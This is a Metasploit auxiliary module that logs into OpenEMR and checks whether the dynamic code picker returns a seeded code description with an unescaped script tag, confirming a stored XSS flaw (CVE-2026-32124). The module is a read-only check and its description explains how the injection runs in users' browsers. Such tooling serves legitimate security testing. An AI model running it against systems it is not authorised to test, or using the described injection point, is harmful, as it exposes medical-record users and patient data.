##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Dynamic Code Picker Stored XSS (code_text)',
        'Description' => %q{
          Stored DOM XSS (CWE-79) in OpenEMR prior to 8.0.0.1. The dynamic code picker AJAX
          endpoint (interface/patient_file/encounter/find_code_dynamic_ajax.php) returns each
          code's code_text through json_encode WITHOUT JSON_HEX_TAG, so a code description
          containing a <script> tag is emitted with the tag unescaped. DataTables then renders it
          via innerHTML, executing the script in the browser of every user who uses the picker.
          This module confirms the flaw read-only against a benign marker code (seed a code whose
          code_text is a marked <script>, then query the picker and verify the tag is returned
          unescaped - the JSON parser undoes the cosmetic \/ escaping client-side).
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-32124']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (code-management/clinical)', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('CODETYPE', [true, 'Code set name the seeded code lives in', 'NCI-CONCEPT-ID']),
        OptString.new('SEARCHTERM', [true, 'Search term matching the seeded code', 'AMNDR32124'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'encounter',
                             'find_code_dynamic_ajax.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'], 'what' => 'codes',
                      'codetype' => datastore['CODETYPE'], 'sSearch' => datastore['SEARCHTERM'],
                      'iDisplayStart' => '0', 'iDisplayLength' => '10' }
    )
    unless res
      print_error('No response from code picker')
      return
    end

    # The endpoint emits pure JSON (echo json_encode($out)), so any literal <script> tag in the
    # body can only come from the injected code_text (code_text_short/DT_RowId carry an HTML-escaped
    # copy, which does not negate the unescaped one in the data column that DataTables renders).
    body = res.body.to_s
    term_present = body.include?(datastore['SEARCHTERM'])
    raw_tag = body.include?('<script>')          # unescaped opening tag => no JSON_HEX_TAG

    print_status("GET find_code_dynamic_ajax.php codetype=#{datastore['CODETYPE']} sSearch=#{datastore['SEARCHTERM']} -> HTTP #{res.code}")
    print_status("seeded code present=#{term_present}, unescaped <script> tag in JSON=#{raw_tag}")

    unless term_present
      print_error('Seeded marker code not found (seed a code in CODETYPE whose code matches SEARCHTERM) - cannot confirm')
      return
    end

    if raw_tag
      print_good('CVE-2026-32124 confirmed - code_text returned with an unescaped <script> tag ' \
                 'in the picker JSON (json_encode without JSON_HEX_TAG); DataTables renders it via ' \
                 'innerHTML. Stored XSS.')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'dynamic code picker code_text stored XSS')
    else
      print_error('Not confirmed (code_text was escaped)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
